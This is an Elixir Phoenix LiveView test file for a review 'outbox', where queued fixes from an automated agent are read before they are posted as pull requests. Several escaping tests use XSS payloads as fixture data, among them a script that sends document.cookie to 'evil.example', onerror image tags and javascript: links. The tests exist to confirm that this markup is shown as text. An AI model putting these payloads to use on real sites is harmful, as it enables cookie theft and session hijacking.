defmodule ClankHubWeb.OutboxLiveTest do
  use ClankHubWeb.ConnCase, async: false

  import Phoenix.LiveViewTest

  @id "greeter-fix-7-l2dw"

  defp put_entry_field(key, value) do
    Fake.update(:entries, fn entries ->
      Enum.map(entries, &if(&1["id"] == @id, do: Map.put(&1, key, value), else: &1))
    end)
  end

  describe "the list" do
    test "shows pending entries", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox")

      assert has_element?(view, "#entry-#{@id} .tag-fix", "fix")
      assert has_element?(view, "#entry-#{@id}", "owner/name#7")
      assert has_element?(view, "#entry-#{@id} a", "Fix #7: greet prints Helo")
      assert has_element?(view, "#entry-#{@id}", "fixed")
      assert has_element?(view, "#entry-greeter-triage-12-9xqa .tag-triage", "triage")
    end

    test "warns when a claim lapses within six hours", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox")

      # The fix entry's claim has 4 hours left; the triage entry's has 20.
      assert has_element?(view, "#entry-#{@id} [data-expiring]")
      refute has_element?(view, "#entry-greeter-triage-12-9xqa [data-expiring]")
    end

    test "says so when nothing is waiting", %{authed: conn} do
      Fake.put(:entries, [])
      {:ok, view, _html} = live(conn, ~p"/outbox")

      assert has_element?(
               view,
               "#outbox-empty",
               "Nothing waiting. Finished work lands here for you to read before it is posted."
             )
    end

    test "decided entries leave the list, and appear under All", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox")
      {:ok, _} = Fake.discard(@id)
      # The fake published outbox.changed; the list re-fetched.
      refute has_element?(view, "#entry-#{@id}")

      {:ok, view, _html} = live(conn, ~p"/outbox?state=all")
      assert has_element?(view, "#entry-#{@id}", "discarded")
    end

    test "a title with markup is escaped", %{authed: conn} do
      put_entry_field("title", "<img src=x onerror=alert(1)>")
      {:ok, _view, html} = live(conn, ~p"/outbox")
      refute html =~ "<img src=x"
      assert html =~ "&lt;img src=x onerror=alert(1)&gt;"
    end
  end

  describe "one entry" do
    test "shows the text, the reported result and the patch", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")

      assert has_element?(view, "#post-title", "Fix #7: greet prints Helo")
      assert has_element?(view, "#post-body h2", "Checks")
      assert has_element?(view, "#post-body code", "greet.sh")

      assert has_element?(
               view,
               ~s(#post-body a[rel="noopener noreferrer nofollow"]),
               "clank@home"
             )

      assert has_element?(view, "#entry-status", "fixed")
      assert has_element?(view, "#entry-changes", "greet.sh +1 -1")

      assert has_element?(view, "#patch .udiff-del .udiff-text", "-printf 'Helo, %s\\n' \"$1\"")
      assert has_element?(view, "#patch .udiff-add .udiff-text", "+printf 'Hello, %s\\n' \"$1\"")
      assert has_element?(view, "#patch .udiff-hunk", "@@ -1,3 +1,3 @@")
      assert has_element?(view, "#claim-warning")
    end

    test "an entry without a patch has no patch panel", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox/greeter-triage-12-9xqa")
      assert has_element?(view, "#post-body", "Reproduced on")
      refute has_element?(view, "#patch")
    end

    test "a script in the body is not rendered as HTML", %{authed: conn} do
      put_entry_field(
        "body",
        "Fixes #7.\n\n<script>fetch('https://evil.example/'+document.cookie)</script>\n\n" <>
          "inline <script>alert(2)</script> and <img src=x onerror=alert(3)>\n\n" <>
          "[click](javascript:alert(4))"
      )

      {:ok, view, html} = live(conn, ~p"/outbox/#{@id}")

      # No script, img or javascript: link exists inside the rendered body.
      refute has_element?(view, "#post-body script")
      refute has_element?(view, "#post-body img")
      refute has_element?(view, "#post-body a")

      # The reader still sees what would be posted, as text.
      assert has_element?(
               view,
               "#post-body",
               "<script>fetch('https://evil.example/'+document.cookie)</script>"
             )

      assert has_element?(view, "#post-body", "<script>alert(2)</script>")

      refute html =~ "<script>fetch"
      refute html =~ "<script>alert(2)"
      refute html =~ "<img src=x"
      refute html =~ ~s(href="javascript:)
      assert html =~ "&lt;script&gt;fetch("
    end

    test "markup in the patch, title and changes is escaped", %{authed: conn} do
      put_entry_field("patch", "@@ -1 +1 @@\n-old\n+<script>alert('patch')</script>\n")
      put_entry_field("title", "<script>alert('title')</script>")
      put_entry_field("changes", ["<b>x</b> +1 -1"])

      {:ok, view, html} = live(conn, ~p"/outbox/#{@id}")

      refute html =~ "<script>alert("
      refute html =~ "<b>x</b>"
      refute has_element?(view, "#patch script")

      assert has_element?(
               view,
               "#patch .udiff-add .udiff-text",
               "+<script>alert('patch')</script>"
             )

      assert has_element?(view, "#post-title", "<script>alert('title')</script>")
    end

    test "a fix says whether clank re-ran its checks", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")
      assert has_element?(view, "#entry-verified", "checks re-run")
      refute has_element?(view, "#entry-unverified")
    end

    test "submit asks first, then posts and shows where", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")

      view |> element("#submit") |> render_click()
      assert has_element?(view, "#confirm", "draft pull request on owner/name")
      # Nothing has been posted yet.
      assert {:ok, %{"state" => "pending"}} = Fake.outbox_entry(@id)

      view |> element("#confirm-submit") |> render_click()

      assert has_element?(view, "#entry-state", "submitted")
      assert has_element?(view, ~s(#posted a[href="https://github.com/owner/name/pull/8"]))
      refute has_element?(view, "#submit")
      refute has_element?(view, "#discard")
    end

    test "cancel leaves the entry alone", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")
      view |> element("#discard") |> render_click()
      assert has_element?(view, "#confirm-discard")
      view |> element("#cancel") |> render_click()

      refute has_element?(view, "#confirm")
      assert has_element?(view, "#submit")
      assert {:ok, %{"state" => "pending"}} = Fake.outbox_entry(@id)
    end

    test "a 409 on submit shows the daemon's message and keeps the entry", %{authed: conn} do
      Fake.fail(:submit, %Error{
        status: 409,
        code: "conflict",
        message: "the label clank:fix was removed from owner/name#7"
      })

      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")
      view |> element("#submit") |> render_click()
      view |> element("#confirm-submit") |> render_click()

      assert has_element?(
               view,
               "#action-error",
               "the label clank:fix was removed from owner/name#7"
             )

      assert has_element?(view, "#entry-state", "pending")
      refute has_element?(view, "#posted")
      # The buttons are back, so the donor can discard instead.
      assert has_element?(view, "#discard")
    end

    test "discard asks first, then drops the entry", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")
      view |> element("#discard") |> render_click()
      view |> element("#confirm-discard") |> render_click()

      assert has_element?(view, "#discarded")
      assert has_element?(view, "#entry-state", "discarded")
      refute has_element?(view, "#submit")
    end

    test "a 409 on discard shows the daemon's message", %{authed: conn} do
      Fake.fail(:discard, %Error{
        status: 409,
        code: "conflict",
        message: "this entry was already submitted"
      })

      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")
      view |> element("#discard") |> render_click()
      view |> element("#confirm-discard") |> render_click()
      assert has_element?(view, "#action-error", "this entry was already submitted")
    end

    test "a dry-run entry can be discarded but not submitted", %{authed: conn} do
      put_entry_field("state", "dry-run")
      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")
      refute has_element?(view, "#submit")
      assert has_element?(view, "#discard")
      assert has_element?(view, "#actions", "dry-run mode")
    end

    test "a posted url that is not http is shown as text, not a link", %{authed: conn} do
      put_entry_field("state", "submitted")
      put_entry_field("url", "javascript:alert(1)")
      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")
      refute has_element?(view, "#posted a")
      assert has_element?(view, "#posted", "javascript:alert(1)")
    end

    test "an entry that does not exist says so", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox/nope")
      assert has_element?(view, "#entry-missing", "no outbox entry matches `nope`")
    end

    test "an entry changed elsewhere is re-read", %{authed: conn} do
      {:ok, view, _html} = live(conn, ~p"/outbox/#{@id}")
      {:ok, _} = Fake.submit(@id)
      assert has_element?(view, "#entry-state", "submitted")
    end
  end
end
